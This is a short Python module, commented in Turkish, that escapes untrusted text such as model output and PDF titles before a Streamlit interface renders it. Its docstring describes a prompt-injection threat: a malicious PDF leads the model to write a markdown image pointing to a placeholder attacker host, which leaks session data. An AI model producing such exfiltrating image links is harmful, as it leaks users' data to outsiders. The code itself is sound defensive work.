"""Güvenilmeyen metnin (model çıktısı, PDF başlığı, alıntı) arayüzde güvenli gösterimi.

Tehdit: zararlı bir PDF, modele `![x](https://saldirgan.example/?veri=...)` yazdırabilir. Streamlit bunu görsel olarak
çizerse tarayıcı adresi KENDİLİĞİNDEN açar ve oturumdaki bilgi dışarı sızar. Bağlantılar da kullanıcıyı kandırabilir.

Yöntem: tehlikeli kalıpları tek tek aramak yerine bağlantı, görsel ve HTML kurabilen karakterler kaçışlanır; metin
okunur kalır ama hiçbir şey yüklenmez. Düz adresler tıklanamayan kod metnine çevrilir. Kalın yazı, liste ve tablo korunur.
"""
from __future__ import annotations

import re

# Bağlantı/görsel/HTML/kod/HTML varlığı/LaTeX başlatabilen karakterler. Ters bölü de listede: aksi halde metindeki "\["
# bizim kaçışımızı iptal ederdi.
_SPECIAL = re.compile(r"([\\`\[\]<>&$])")
# GFM düz adresleri kendisi bağlantıya çevirir; kaçış bunu engellemez, bu yüzden kod metnine alınır.
_URL = re.compile(r"(?:https?://|ftp://|www\.)[^\s`]+", re.IGNORECASE)


def safe_markdown(text: str | None) -> str:
    """Güvenilmeyen metni st.markdown ve etiketlerde kullanılabilir hale getirir."""
    text = text or ""
    out, last = [], 0
    for m in _URL.finditer(text):
        out += [_SPECIAL.sub(r"\\\1", text[last:m.start()]), f"`{m.group(0)}`"]
        last = m.end()
    out.append(_SPECIAL.sub(r"\\\1", text[last:]))
    return "".join(out)
